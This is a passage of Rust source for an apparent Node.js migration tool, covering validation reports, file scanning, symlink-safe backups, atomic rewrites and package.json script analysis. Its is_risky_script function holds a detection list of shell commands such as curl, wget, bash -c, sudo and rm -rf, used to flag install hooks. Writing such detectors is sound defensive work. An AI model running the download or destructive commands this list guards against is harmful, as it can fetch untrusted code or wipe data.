            '\'' => escaped.push_str("&#39;"),
            _ => escaped.push(ch),
        }
    }
    escaped
}

#[must_use]
pub fn render_validate_report(report: &MigrationValidateReport) -> String {
    let mut output = String::new();
    let _ = writeln!(&mut output, "franken-node migrate validate");
    let _ = writeln!(&mut output, "target: {}", report.project_path);
    let _ = writeln!(&mut output, "status: {}", report.status.as_str());
    let _ = writeln!(
        &mut output,
        "scope: {}; lockstep_required={}; lockstep_performed={}; release_certification=false",
        report.validation_scope, report.lockstep_required, report.lockstep_performed,
    );
    let _ = writeln!(
        &mut output,
        "summary: checks={} blocking_findings={} warning_findings={}",
        report.checks.len(),
        report.blocking_findings.len(),
        report.warning_findings.len()
    );
    #[cfg(target_os = "linux")]
    if let Some(dependencies) = &report.dependency_admission {
        let _ = writeln!(
            &mut output,
            "npm dependencies: packages={} manifests={} captured_inputs={} review_findings={}",
            dependencies.packages_scanned,
            dependencies.manifests_scanned,
            dependencies.inputs.len(),
            dependencies.findings.len()
        );
        let _ = writeln!(&mut output, "dependency scope: {}", dependencies.scope);
    }
    let _ = writeln!(&mut output, "checks:");
    for check in &report.checks {
        let _ = writeln!(
            &mut output,
            "- [{}] {} {}",
            check.id,
            if check.passed { "PASS" } else { "FAIL" },
            check.message
        );
        if !check.passed
            && let Some(remediation) = &check.remediation
        {
            let _ = writeln!(&mut output, "  remediation: {remediation}");
        }
    }

    if !report.blocking_findings.is_empty() {
        let _ = writeln!(
            &mut output,
            "blocking findings ({}):",
            report.blocking_findings.len()
        );
        for finding in &report.blocking_findings {
            let _ = writeln!(
                &mut output,
                "- [{}] {}{}",
                finding.id,
                finding.message,
                finding
                    .path
                    .as_ref()
                    .map_or_else(String::new, |path| format!(" (path: {path})"))
            );
        }
    }

    output
}

fn collect_project_files(root: &Path) -> anyhow::Result<Vec<PathBuf>> {
    collect_project_files_with_caps(root, MAX_PROJECT_FILES, MAX_PENDING_DIRS)
}

fn collect_project_files_with_caps(
    root: &Path,
    max_files: usize,
    max_pending_dirs: usize,
) -> anyhow::Result<Vec<PathBuf>> {
    let mut files = Vec::new();
    let mut pending = vec![root.to_path_buf()];

    while let Some(dir) = pending.pop() {
        let entries = std::fs::read_dir(&dir)
            .map_err(|err| anyhow::anyhow!("failed to read directory {}: {err}", dir.display()))?;

        for entry in entries {
            let entry = entry.map_err(|err| {
                anyhow::anyhow!("failed to read directory entry in {}: {err}", dir.display())
            })?;
            let path = entry.path();
            let file_type = entry.file_type().map_err(|err| {
                anyhow::anyhow!("failed to read file type for {}: {err}", path.display())
            })?;
            if file_type.is_symlink() {
                continue;
            }
            if file_type.is_dir() {
                if should_skip_dir(&path) {
                    continue;
                }
                if pending.len() >= max_pending_dirs {
                    anyhow::bail!(
                        "migration scan exceeded pending directory cap {} under {}",
                        max_pending_dirs,
                        root.display()
                    );
                }
                pending.push(path);
            } else if file_type.is_file() {
                if files.len() >= max_files {
                    anyhow::bail!(
                        "migration scan exceeded file cap {} under {}",
                        max_files,
                        root.display()
                    );
                }
                files.push(path);
            }
        }
    }

    files.sort();
    Ok(files)
}

fn should_skip_dir(path: &Path) -> bool {
    path.file_name()
        .and_then(std::ffi::OsStr::to_str)
        .is_some_and(|name| {
            matches!(
                name,
                ".git"
                    | "target"
                    | "node_modules"
                    | ".beads"
                    | ".venv"
                    | ".next"
                    | MIGRATION_BACKUP_DIR
            )
        })
}

fn is_migration_source_file(path: &Path) -> bool {
    path.extension()
        .and_then(std::ffi::OsStr::to_str)
        .is_some_and(|extension| {
            matches!(
                extension.to_ascii_lowercase().as_str(),
                "js" | "cjs" | "mjs" | "jsx" | "ts" | "tsx" | "mts" | "cts"
            )
        })
}

fn is_typescript_source_file(path: &Path) -> bool {
    path.extension()
        .and_then(std::ffi::OsStr::to_str)
        .is_some_and(|extension| {
            matches!(
                extension.to_ascii_lowercase().as_str(),
                "ts" | "tsx" | "mts" | "cts"
            )
        })
}

fn classify_source_module_format(
    project_path: &Path,
    source_path: &Path,
) -> anyhow::Result<SourceModuleFormat> {
    let extension = source_path.extension().and_then(std::ffi::OsStr::to_str);
    match extension.map(str::to_ascii_lowercase).as_deref() {
        Some("mjs" | "mts") => Ok(SourceModuleFormat::Esm),
        Some("cjs" | "cts") => Ok(SourceModuleFormat::CommonJs),
        Some("js" | "jsx" | "ts" | "tsx") => {
            nearest_package_format(project_path, source_path, extension == Some("js"))
        }
        _ => Ok(SourceModuleFormat::CommonJs),
    }
}

fn nearest_package_format(
    project_path: &Path,
    source_path: &Path,
    detect_typeless_js: bool,
) -> anyhow::Result<SourceModuleFormat> {
    let project_root = std::fs::canonicalize(project_path)?;
    let source = std::fs::canonicalize(source_path)?;
    anyhow::ensure!(
        source.starts_with(&project_root),
        "module source outside project root"
    );
    for directory in source.ancestors().skip(1) {
        if !directory.starts_with(&project_root) {
            break;
        }
        let manifest = directory.join("package.json");
        match std::fs::symlink_metadata(&manifest) {
            Err(err) if err.kind() == io::ErrorKind::NotFound => continue,
            Err(err) => anyhow::bail!(
                "cannot inspect module type in {}: {err}",
                manifest.display()
            ),
            Ok(_) => {}
        }
        let manifest =
            canonicalize_project_package_manifest_path(&project_root, &manifest, "module type")?;
        let raw = read_file_bounded(&manifest)?;
        let package: serde_json::Map<String, serde_json::Value> = serde_json::from_str(&raw)
            .map_err(|err| {
                anyhow::anyhow!("invalid package manifest {}: {err}", manifest.display())
            })?;
        return match package.get("type") {
            Some(value) if value.as_str() == Some("module") => Ok(SourceModuleFormat::Esm),
            Some(value) if value.as_str() == Some("commonjs") => Ok(SourceModuleFormat::CommonJs),
            None if detect_typeless_js => Ok(SourceModuleFormat::TypelessJs),
            None => Ok(SourceModuleFormat::CommonJs),
            Some(_) => anyhow::bail!("unrecognized package type in {}", manifest.display()),
        };
    }
    // A controlling package outside the project is not available as evidence.
    Ok(SourceModuleFormat::CommonJs)
}

/// SECURITY: Creates backup directory structure safely, preventing TOCTOU race conditions
/// where symlinks could be placed between validation and directory creation.
/// Creates each directory component incrementally with symlink validation at each step.
#[cfg(any(test, not(target_os = "linux")))]
fn create_backup_directory_safe(project_path: &Path, backup_path: &Path) -> anyhow::Result<()> {
    let backup_root = project_path.join(MIGRATION_BACKUP_DIR);

    // Ensure backup root exists and validate it's not a symlink (TOCTOU-safe)
    if let Err(err) = std::fs::create_dir(&backup_root)
        && err.kind() != std::io::ErrorKind::AlreadyExists
    {
        return Err(anyhow::anyhow!(
            "failed creating backup root directory {}: {err}",
            backup_root.display()
        ));
    }

    // Validate backup root is not a symlink (race-resistant check)
    let backup_root_metadata = std::fs::symlink_metadata(&backup_root).map_err(|err| {
        anyhow::anyhow!(
            "failed reading backup root metadata {}: {err}",
            backup_root.display()
        )
    })?;
    if backup_root_metadata.file_type().is_symlink() {
        anyhow::bail!(
            "refusing to use symlinked backup root directory {}",
            backup_root.display()
        );
    }

    let backup_parent = backup_path.parent().ok_or_else(|| {
        anyhow::anyhow!(
            "failed resolving backup parent directory for {}",
            backup_path.display()
        )
    })?;

    // Create each parent directory component incrementally with symlink validation.
    // The final backup path component is the destination file and must not be
    // created as a directory.
    if let Ok(relative_backup_path) = backup_parent.strip_prefix(&backup_root) {
        let mut current_path = backup_root.clone();

        for component in relative_backup_path.components() {
            if let std::path::Component::Normal(name) = component {
                current_path = current_path.join(name);

                // Create directory component atomically (TOCTOU-safe)
                if let Err(err) = std::fs::create_dir(&current_path)
                    && err.kind() != std::io::ErrorKind::AlreadyExists
                {
                    return Err(anyhow::anyhow!(
                        "failed creating backup directory component {}: {err}",
                        current_path.display()
                    ));
                }

                // SECURITY: Validate the just-created/existing directory is not a symlink
                // This prevents TOCTOU where symlink is placed after creation
                let metadata = std::fs::symlink_metadata(&current_path).map_err(|err| {
                    anyhow::anyhow!(
                        "failed reading backup path component metadata {}: {err}",
                        current_path.display()
                    )
                })?;
                if metadata.file_type().is_symlink() {
                    anyhow::bail!(
                        "refusing to use symlinked backup path component {}",
                        current_path.display()
                    );
                }
            }
        }
    }

    Ok(())
}

/// SECURITY: Validates that no component in the backup path is a symlink to prevent
/// directory traversal attacks. Checks the backup root directory and all parent
/// directories up to the project root.
#[cfg(any(test, not(target_os = "linux")))]
fn validate_backup_path_no_symlinks(project_path: &Path, backup_path: &Path) -> anyhow::Result<()> {
    let backup_root = project_path.join(MIGRATION_BACKUP_DIR);

    // Check if backup root directory exists and is not a symlink
    if backup_root.exists() {
        let metadata = std::fs::symlink_metadata(&backup_root).map_err(|err| {
            anyhow::anyhow!(
                "failed reading backup root metadata {}: {err}",
                backup_root.display()
            )
        })?;
        if metadata.file_type().is_symlink() {
            anyhow::bail!(
                "refusing to use symlinked backup root directory {}",
                backup_root.display()
            );
        }
    }

    if let Ok(relative_backup_path) = backup_path.strip_prefix(&backup_root) {
        // Check each component of the backup path for symlinks
        let mut current_path = backup_root.clone();
        for component in relative_backup_path.components() {
            if let std::path::Component::Normal(name) = component {
                current_path = current_path.join(name);
                if current_path.exists() {
                    let metadata = std::fs::symlink_metadata(&current_path).map_err(|err| {
                        anyhow::anyhow!(
                            "failed reading backup path component metadata {}: {err}",
                            current_path.display()
                        )
                    })?;
                    if metadata.file_type().is_symlink() {
                        anyhow::bail!(
                            "refusing to use symlinked backup path component {}",
                            current_path.display()
                        );
                    }
                }
            }
        }
    }

    Ok(())
}

#[cfg(any(test, not(target_os = "linux")))]
fn write_migration_backup(
    project_path: &Path,
    source_path: &Path,
    original_content: &str,
) -> anyhow::Result<PathBuf> {
    let relative_path = source_path.strip_prefix(project_path).map_err(|err| {
        anyhow::anyhow!(
            "failed resolving migration backup path for {}: {err}",
            source_path.display()
        )
    })?;
    let backup_path = project_path.join(MIGRATION_BACKUP_DIR).join(relative_path);

    // SECURITY: Create backup directories safely to prevent TOCTOU race conditions
    // where symlinks could be placed between validation and directory creation
    create_backup_directory_safe(project_path, &backup_path)?;
    validate_backup_path_no_symlinks(project_path, &backup_path)?;

    match read_file_bounded(&backup_path) {
        Ok(existing) if existing == original_content => return Ok(backup_path),
        Ok(_) => {
            anyhow::bail!(
                "refusing to overwrite existing migration backup {} with different content",
                backup_path.display()
            );
        }
        Err(err) if err.kind() == io::ErrorKind::NotFound => {}
        Err(err) => {
            anyhow::bail!(
                "failed reading existing migration backup {}: {err}",
                backup_path.display()
            );
        }
    }

    // SECURITY: Final validation before write to prevent symlink race
    // Check that backup_path itself and parent directory are not symlinks
    if let Some(parent) = backup_path.parent() {
        let parent_metadata = std::fs::symlink_metadata(parent).map_err(|err| {
            anyhow::anyhow!(
                "failed reading backup parent directory metadata {}: {err}",
                parent.display()
            )
        })?;
        if parent_metadata.file_type().is_symlink() {
            anyhow::bail!(
                "refusing to write to backup file with symlinked parent directory {}",
                parent.display()
            );
        }
    }

    std::fs::write(&backup_path, original_content.as_bytes()).map_err(|err| {
        anyhow::anyhow!(
            "failed writing migration backup {}: {err}",
            backup_path.display()
        )
    })?;
    Ok(backup_path)
}

#[cfg(any(test, not(target_os = "linux")))]
fn write_migration_file_atomically(
    project_path: &Path,
    source_path: &Path,
    rewritten_content: &str,
) -> anyhow::Result<()> {
    let project_root = std::fs::canonicalize(project_path).map_err(|err| {
        anyhow::anyhow!(
            "failed canonicalizing migration project root {}: {err}",
            project_path.display()
        )
    })?;
    let metadata = std::fs::symlink_metadata(source_path).map_err(|err| {
        anyhow::anyhow!(
            "failed reading rewrite target metadata {}: {err}",
            source_path.display()
        )
    })?;
    if metadata.file_type().is_symlink() {
        anyhow::bail!(
            "refusing to rewrite symlinked migration target {}",
            source_path.display()
        );
    }
    if !metadata.file_type().is_file() {
        anyhow::bail!(
            "refusing to rewrite non-file migration target {}",
            source_path.display()
        );
    }

    let parent = source_path.parent().ok_or_else(|| {
        anyhow::anyhow!(
            "migration rewrite target has no parent directory: {}",
            source_path.display()
        )
    })?;
    let canonical_parent = std::fs::canonicalize(parent).map_err(|err| {
        anyhow::anyhow!(
            "failed canonicalizing rewrite target directory {}: {err}",
            parent.display()
        )
    })?;
    if !canonical_parent.starts_with(&project_root) {
        anyhow::bail!(
            "refusing to rewrite migration target outside project root: {}",
            source_path.display()
        );
    }

    let file_name = source_path.file_name().ok_or_else(|| {
        anyhow::anyhow!(
            "migration rewrite target has no file name: {}",
            source_path.display()
        )
    })?;
    let target_path = canonical_parent.join(file_name);
    let mut temp_file = tempfile::NamedTempFile::new_in(&canonical_parent).map_err(|err| {
        anyhow::anyhow!(
            "failed creating temporary rewrite file in {}: {err}",
            canonical_parent.display()
        )
    })?;
    temp_file
        .write_all(rewritten_content.as_bytes())
        .map_err(|err| {
            anyhow::anyhow!(
                "failed writing temporary rewrite file for {}: {err}",
                source_path.display()
            )
        })?;
    temp_file.as_file_mut().sync_all().map_err(|err| {
        anyhow::anyhow!(
            "failed syncing temporary rewrite file for {}: {err}",
            source_path.display()
        )
    })?;
    temp_file.persist(&target_path).map_err(|err| {
        anyhow::anyhow!(
            "failed atomically replacing rewritten migration target {}: {}",
            target_path.display(),
            err.error
        )
    })?;
    Ok(())
}

fn plan_source_rewrite(
    project_path: &Path,
    path: &Path,
    source: &str,
) -> (MigrationRewriteAction, module_specifiers::Rewrite) {
    use MigrationRewriteAction::{ManualModuleReview, RewriteCommonJsRequire, RewriteEsmImport};
    if is_typescript_source_file(path) {
        return (RewriteEsmImport, rewrite_esm_imports(source, path));
    }
    match classify_source_module_format(project_path, path) {
        Ok(SourceModuleFormat::Esm) => (RewriteEsmImport, rewrite_esm_imports(source, path)),
        Ok(SourceModuleFormat::CommonJs) => {
            (RewriteCommonJsRequire, rewrite_commonjs_requires(source))
        }
        Ok(SourceModuleFormat::TypelessJs) => {
            let deadline = Instant::now() + Duration::from_secs(2);
            match module_specifiers::rewrite_typeless_js(source, deadline) {
                Ok((true, rewrite)) => (RewriteEsmImport, rewrite),
                Ok((false, rewrite)) => (RewriteCommonJsRequire, rewrite),
                Err(reason) => (ManualModuleReview, manual_source_rewrite(source, reason)),
            }
        }
        Err(err) => (
            ManualModuleReview,
            manual_source_rewrite(source, err.to_string()),
        ),
    }
}

fn manual_source_rewrite(source: &str, reason: String) -> module_specifiers::Rewrite {
    module_specifiers::Rewrite {
        rewritten_content: source.to_owned(),
        rewrite_count: 0,
        manual_findings: vec![reason],
    }
}

fn rewrite_commonjs_requires(source: &str) -> module_specifiers::Rewrite {
    let deadline = Instant::now() + Duration::from_secs(2);
    match module_specifiers::rewrite_commonjs(source, deadline) {
        Ok((rewritten_content, rewrite_count)) => module_specifiers::Rewrite {
            rewritten_content,
            rewrite_count,
            manual_findings: Vec::new(),
        },
        Err(reason) => manual_source_rewrite(source, reason),
    }
}

fn rewrite_esm_imports(source: &str, path: &Path) -> module_specifiers::Rewrite {
    if is_typescript_source_file(path) {
        let tsx = path
            .extension()
            .and_then(std::ffi::OsStr::to_str)
            .is_some_and(|extension| extension.eq_ignore_ascii_case("tsx"));
        module_specifiers::rewrite_typescript(source, tsx)
    } else {
        module_specifiers::rewrite_esm(source)
    }
}

fn is_lockfile(name: &str) -> bool {
    matches!(
        name,
        "package-lock.json"
            | "npm-shrinkwrap.json"
            | "pnpm-lock.yaml"
            | "yarn.lock"
            | "bun.lockb"
            | "bun.lock"
    )
}

/// Risk scoring and validation consume these rows. Never evict a finding to
/// make room for a newer one, including when appending project-wide summaries.
fn push_audit_finding(
    findings: &mut Vec<MigrationAuditFinding>,
    finding: MigrationAuditFinding,
) -> anyhow::Result<()> {
    anyhow::ensure!(
        findings.len() < MAX_TOTAL_FINDINGS,
        "combined migration audit exceeds its complete-report finding limit; select a smaller project"
    );
    findings.push(finding);
    Ok(())
}

fn inspect_package_manifest(
    manifest_path: &Path,
    relative_path: &str,
    findings: &mut Vec<MigrationAuditFinding>,
    scripts_flagged: &mut usize,
    engine_gaps: &mut usize,
) -> anyhow::Result<()> {
    let raw = match read_file_bounded(manifest_path) {
        Ok(content) => content,
        Err(err) => {
            return push_audit_finding(findings, MigrationAuditFinding {
                id: String::new(),
                category: MigrationCategory::Project,
                severity: MigrationSeverity::High,
                message: format!("failed to read package manifest: {err}"),
                path: Some(relative_path.to_string()),
                recommendation: Some(
                    "Ensure package.json is readable so migration audit can classify dependencies."
                        .to_string(),
                ),
            });
        }
    };

    let parsed: std::collections::BTreeMap<String, serde_json::Value> =
        match serde_json::from_str(&raw) {
            Ok(value) => value,
            Err(err) => {
                return push_audit_finding(
                    findings,
                    MigrationAuditFinding {
                        id: String::new(),
                        category: MigrationCategory::Project,
                        severity: MigrationSeverity::High,
                        message: format!("invalid package.json JSON: {err}"),
                        path: Some(relative_path.to_string()),
                        recommendation: Some(
                            "Fix package.json syntax before running migration rewrite/validate."
                                .to_string(),
                        ),
                    },
                );
            }
        };

    if parsed
        .get("engines")
        .and_then(serde_json::Value::as_object)
        .and_then(|engines| engines.get("node"))
        .is_none()
    {
        *engine_gaps = engine_gaps.saturating_add(1);
        push_capped_script_finding(
            findings,
            ScriptFindingKind::MissingNodeEngine,
            relative_path,
            *engine_gaps,
        )?;
    }

    if let Some(scripts) = parsed.get("scripts").and_then(serde_json::Value::as_object) {
        for (script_name, command_value) in scripts {
            let Some(command) = command_value.as_str() else {
                continue;
            };
            if is_risky_script(script_name, command) {
                *scripts_flagged = scripts_flagged.saturating_add(1);
                push_capped_script_finding(
                    findings,
                    ScriptFindingKind::Risky,
                    relative_path,
                    *scripts_flagged,
                )?;
            }
        }
    }
    Ok(())
}

fn push_capped_script_finding(
    findings: &mut Vec<MigrationAuditFinding>,
    kind: ScriptFindingKind,
    relative_path: &str,
    count: usize,
) -> anyhow::Result<()> {
    if count > MAX_FINDINGS_PER_CATEGORY {
        return Ok(());
    }

    let (category, severity, message, recommendation) = match kind {
        ScriptFindingKind::Risky => (
            MigrationCategory::Scripts,
            MigrationSeverity::High,
            "risky install/build script pattern detected in package.json".to_string(),
            "Replace dynamic install hooks with deterministic build steps before migration."
                .to_string(),
        ),
        ScriptFindingKind::MissingNodeEngine => (
            MigrationCategory::Runtime,
            MigrationSeverity::Low,
            "package.json is missing engines.node version pin".to_string(),
            "Add engines.node to reduce runtime drift during migration verification.".to_string(),
        ),
    };

    push_audit_finding(
        findings,
        MigrationAuditFinding {
            id: String::new(),
            category,
            severity,
            message,
            path: Some(relative_path.to_string()),
            recommendation: Some(recommendation),
        },
    )
}

fn is_risky_script(script_name: &str, command: &str) -> bool {
    let script = script_name.to_ascii_lowercase();
    let cmd = command.to_ascii_lowercase();
    let install_hook = matches!(script.as_str(), "preinstall" | "install" | "postinstall");
    let risky_terms = [
        "curl ",
        "wget ",
        "chmod +x",
        "bash -c",
        "powershell ",
        "sudo ",
        "rm -rf",
        "node-gyp",
    ];

    install_hook || risky_terms.iter().any(|term| cmd.contains(term))
}

fn ensure_node_engine_pin(manifest: &mut serde_json::Value) -> bool {
    let Some(root) = manifest.as_object_mut() else {
        return false;
    };
    let engines = root
        .entry("engines".to_string())
        .or_insert_with(|| serde_json::json!({}));

    let Some(engines_obj) = engines.as_object_mut() else {
        return false;
    };

    if engines_obj
        .get("node")
        .and_then(serde_json::Value::as_str)
        .is_some_and(|value| !value.trim().is_empty())
    {
        return false;
    }

    engines_obj.insert("node".to_string(), serde_json::json!(">=20 <23"));
    true
}

fn collect_package_script_rewrites(
    manifest: &serde_json::Value,
    manifest_dir: &Path,
) -> (Vec<PackageScriptRewrite>, Vec<String>) {
    let mut rewrites = Vec::new();
    let mut reviews = Vec::new();
    let Some(scripts) = manifest
        .get("scripts")
        .and_then(serde_json::Value::as_object)
    else {
        return (rewrites, reviews);
    };
    for (index, (script_name, command_value)) in scripts.iter().enumerate() {
        if index == MAX_TOTAL_FINDINGS {
            reviews.push(
                "additional package scripts exceed the migration analysis limit; manual migration required".into(),
            );
            break;
        }
        let Some(command) = command_value.as_str() else {
            continue;
        };
        match classify_package_script_command(script_name, command, manifest_dir) {
            Ok(Some(rewrite)) => rewrites.push(rewrite),
            Ok(None) => {}
            Err(reason) => reviews.push(format!("script `{script_name}`: {reason}")),
        }
    }
    rewrites.sort_by(|left, right| left.script_name.cmp(&right.script_name));
    (rewrites, reviews)
}

fn classify_package_script_command(
    script_name: &str,
    command: &str,
    manifest_dir: &Path,
) -> Result<Option<PackageScriptRewrite>, String> {
    let tokens = tokenize_package_script_command(command).ok_or_else(|| {
        "unsupported shell syntax or token limit; no partial script rewrite applied".to_owned()
    })?;
    let mut entrypoints = Vec::new();
    let mut changed_directory = false;
    let mut replacements = Vec::new();
    let mut segment_start = 0_usize;
    while segment_start < tokens.len() {
        let segment_end = tokens[segment_start..]
            .iter()
            .position(|token| token.kind != PackageScriptShellTokenKind::Word)
            .map_or(tokens.len(), |offset| segment_start.saturating_add(offset));
        let segment = &tokens[segment_start..segment_end];
        if let Some(command_match) =
            classify_package_script_segment(segment, segment_end == tokens.len())?
        {
            if changed_directory {
                return Err(
                    "runtime after a shell directory change requires manual migration".into(),
                );
            }
            if smoke_directory::explicit(&command_match.entry_path) {
                // No shell prelude, cwd changes or wrapper may alter the directory
                // whose manifest the migration planner is checking.
                let (operand, _) = parse_migration_smoke_invocation(command)?;
                smoke_directory::resolve(manifest_dir, &operand)
                    .map_err(|error| format!("cannot migrate directory invocation: {error:#}"))?;
            }
            let entry = (command_match.runtime, command_match.entry_path);
            if !entrypoints.contains(&entry) {
                if entrypoints.len() == MAX_FINDINGS_PER_CATEGORY {
                    return Err(
                        "runtime entrypoint limit exceeded; manual migration required".into(),
                    );
                }
                entrypoints.push(entry);
            }
            if let Some(replacement) = command_match.replacement {
                if replacements.len() == MAX_FINDINGS_PER_CATEGORY {
                    return Err(
                        "runtime command limit exceeded; no partial script rewrite applied".into(),
                    );
                }
                replacements.push(replacement);
            }
        }
        if segment
            .get(skip_shell_env_assignments(segment, 0))
            .is_some_and(|token| {
                matches!(
                    token.unquoted.as_str(),
                    "cd" | "pushd" | "popd" | "." | "source"
                )
            })
        {
            changed_directory = true;
        }
        segment_start = segment_end.saturating_add(1);
    }
    if entrypoints.is_empty() {
        return Ok(None);
    }
    if !replacements.is_empty() {
        // Earlier standalone assignments and exports can affect a later
        // runtime command. Inspect them only after finding a real rewrite;
        // text printed by unrelated commands is not runtime configuration.
        for segment in tokens.split(|token| token.kind != PackageScriptShellTokenKind::Word) {
            let assignment_end = skip_shell_env_assignments(segment, 0);
            if assignment_end == segment.len() {
                reject_package_script_runtime_environment(&segment[..assignment_end])?;
            }
            if segment
                .get(assignment_end)
                .is_some_and(|token| token.unquoted == "export")
            {
                reject_package_script_runtime_environment(&segment[..assignment_end])?;
                reject_package_script_runtime_environment(
                    &segment[assignment_end.saturating_add(1)..],
                )?;
            }
        }
    }
    let rewritten_command = (!replacements.is_empty())
        .then(|| apply_package_script_runtime_replacements(command, &replacements));
    Ok(Some(PackageScriptRewrite {
        script_name: script_name.to_string(),
        entrypoints,
        original_command: command.to_string(),
        rewritten_command,
    }))
}

fn classify_package_script_segment(
    tokens: &[PackageScriptShellToken],
    final_segment: bool,
) -> Result<Option<PackageScriptCommandMatch>, String> {
    if tokens.is_empty() {
        return Ok(None);
    }

    let mut command_index = skip_shell_env_assignments(tokens, 0);
    if tokens
        .get(command_index)
        .is_some_and(|token| token.unquoted == "env")
    {
        command_index = skip_shell_env_assignments(tokens, command_index.saturating_add(1));
        if tokens
            .get(command_index)
            .is_some_and(|token| token.unquoted.starts_with('-'))
        {
            return Err(
                "env wrapper options require manual migration; no partial script rewrite applied"
                    .into(),
            );
        }
    }
    if tokens
        .get(command_index)
        .is_some_and(|token| token.unquoted == "cross-env-shell")
    {
        return Err(
            "cross-env-shell requires manual migration; no partial script rewrite applied".into(),
        );
    }
    if tokens
        .get(command_index)
        .is_some_and(|token| token.unquoted == "cross-env")
    {
        command_index = skip_shell_env_assignments(tokens, command_index.saturating_add(1));
    }

    let runtime_index =
        package_manager_wrapped_runtime_index(tokens, command_index).unwrap_or(command_index);
    let Some(runtime_token) = tokens.get(runtime_index) else {
        return Ok(None);
    };
    let Some(runtime) = package_script_runtime_from_word(&runtime_token.unquoted) else {
        if runtime_index != command_index && runtime_token.unquoted.starts_with('-') {
            return Err("package executor options require manual migration; no partial script rewrite applied".into());
        }
        return Ok(None);
    };

    if runtime == PackageScriptRuntime::FrankenNode {
        if tokens
            .get(runtime_index.saturating_add(1))
            .is_some_and(|token| is_package_script_entry_path(&token.unquoted, runtime))
        {
            return Err("legacy franken-node package invocation lacks the run subcommand; manual migration required".into());
        }
        let Some(entry_index) = package_script_entry_index(tokens, runtime_index) else {
            return Ok(None);
        };
        let Some(entry_token) = tokens.get(entry_index) else {
            return Ok(None);
        };
        if entry_token.expands || !is_package_script_entry_path(&entry_token.unquoted, runtime) {
            return Ok(None);
        }
        if !tokens
            .get(runtime_index.saturating_add(1))
            .is_some_and(|token| token.unquoted == "run")
        {
            return Err("legacy franken-node package invocation lacks the run subcommand; manual migration required".into());
        }
        return Ok(Some(PackageScriptCommandMatch {
            runtime,
            entry_path: entry_token.unquoted.clone(),
            replacement: None,
        }));
    }

    reject_package_script_runtime_environment(&tokens[..runtime_index])?;
    let mut entry_index = runtime_index.saturating_add(1);
    if tokens
        .get(entry_index)
        .is_some_and(|token| token.unquoted == "--")
    {
        entry_index = entry_index.saturating_add(1);
    }
    let Some(entry_token) = tokens.get(entry_index) else {
        return Err(
            "runtime command has no supported entry point; manual migration required".into(),
        );
    };
    let entry_path = entry_token.unquoted.as_str();
    if entry_path.starts_with('-') {
        return Err("runtime options and option-like entry paths require manual migration; no partial script rewrite applied".into());
    }
    if entry_token.expands
        || !is_package_script_entry_path(entry_path, runtime)
        || Path::new(entry_path).is_absolute()
        || entry_path.contains('\\')
        || entry_path.contains('\0')
        || entry_path.split('/').any(|part| part == "..")
    {
        return Err("runtime entry must be a static project-relative JavaScript/TypeScript path; no partial script rewrite applied".into());
    }

    let mut guest_start = entry_index.saturating_add(1);
    let mut replacement_end = entry_token.end;
    if runtime == PackageScriptRuntime::Bun {
        if tokens.get(guest_start).is_some_and(|token| token.expands) {
            return Err("Bun's leading guest argument may expand to a runtime separator; manual migration required without a literal invocation".into());
        }
        if let Some(separator) = tokens.get(guest_start)
            && separator.unquoted == "--"
        {
            // Bun consumes exactly this first post-entry separator. Replace
            // it together with the runtime prefix, retaining any later '--'
            // as guest data. Node never consumes a post-entry separator.
            replacement_end = separator.end;
            guest_start += 1;
        }
    }
    let mut replacement = format!("franken-node run --console-only {}", entry_token.raw);
    // npm appends caller-supplied argv to the end of a package script.
    // Even a Node script with no inline arguments needs this delimiter, so
    // later option-looking guest arguments remain data on the native CLI.
    if guest_start < tokens.len() || (runtime == PackageScriptRuntime::Node && final_segment) {
        replacement.push_str(" --");
    }
    Ok(Some(PackageScriptCommandMatch {
        runtime,
        entry_path: entry_path.to_string(),
        replacement: Some((runtime_token.start, replacement_end, replacement)),
    }))
}

fn reject_package_script_runtime_environment(
    tokens: &[PackageScriptShellToken],
) -> Result<(), String> {
    for token in tokens {
        let (name, value) = token
            .unquoted
            .split_once('=')
            .map_or((token.unquoted.as_str(), None), |(name, value)| {
                (name, Some(value))
            });
        let normalized = name.to_ascii_uppercase();
        let runtime_control = matches!(
            normalized.as_str(),
            "NODE_OPTIONS" | "BUN_OPTIONS" | "NODE_PATH" | "LD_PRELOAD" | "DYLD_INSERT_LIBRARIES"
        );
        if normalized.starts_with("FRANKEN_NODE_")
            || (runtime_control && value.is_none_or(|value| !value.is_empty()))
        {
            return Err(format!(
                "runtime control '{name}' cannot be preserved by franken-node run; no partial script rewrite applied"
            ));
        }
    }
    Ok(())
}

fn skip_shell_env_assignments(tokens: &[PackageScriptShellToken], mut index: usize) -> usize {
    while tokens
        .get(index)
        .is_some_and(|token| is_shell_env_assignment(&token.raw))
    {
        index = index.saturating_add(1);
    }
    index
}

fn is_shell_env_assignment(word: &str) -> bool {
    let Some((name, _value)) = word.split_once('=') else {
        return false;
    };
    let mut chars = name.chars();
    let Some(first) = chars.next() else {
        return false;
    };
    (first == '_' || first.is_ascii_alphabetic())
        && chars.all(|ch| ch == '_' || ch.is_ascii_alphanumeric())
}

fn package_manager_wrapped_runtime_index(
    tokens: &[PackageScriptShellToken],
    command_index: usize,
) -> Option<usize> {
    let command = tokens.get(command_index)?.unquoted.as_str();
    match command {
        "npm" | "pnpm" => {
            let subcommand = tokens
                .get(command_index.saturating_add(1))?
                .unquoted
                .as_str();
            if !matches!(subcommand, "exec" | "x" | "dlx") {
                return None;
            }
            Some(skip_package_manager_exec_options(
                tokens,
                command_index.saturating_add(2),
            ))
        }
        "npx" => Some(skip_package_manager_exec_options(
            tokens,
            command_index.saturating_add(1),
        )),
        "yarn" => {
            let next_index = command_index.saturating_add(1);
            let next = tokens.get(next_index)?.unquoted.as_str();
            if next == "exec" {
                Some(skip_package_manager_exec_options(
                    tokens,
                    next_index.saturating_add(1),
                ))
            } else if package_script_runtime_from_word(next).is_some() {
                Some(next_index)
            } else {
                None
            }
        }
        _ => None,
    }
}

fn skip_package_manager_exec_options(
    tokens: &[PackageScriptShellToken],
    mut index: usize,
) -> usize {
    loop {
        let Some(token) = tokens.get(index) else {
            return index;
        };
        let word = token.unquoted.as_str();
        if word == "--" {
            return index.saturating_add(1);
        }
        if matches!(word, "--package" | "-p") {
            index = index.saturating_add(2);
            continue;
        }
        if word.starts_with("--package=") || matches!(word, "--yes" | "-y") {
            index = index.saturating_add(1);
            continue;
        }
        break;
    }
    skip_shell_env_assignments(tokens, index)
}

fn package_script_entry_index(
    tokens: &[PackageScriptShellToken],
    runtime_index: usize,
) -> Option<usize> {
    let mut index = runtime_index.saturating_add(1);
    if tokens.get(runtime_index).is_some_and(|token| {
        package_script_runtime_from_word(&token.unquoted) == Some(PackageScriptRuntime::FrankenNode)
    }) && tokens
        .get(index)
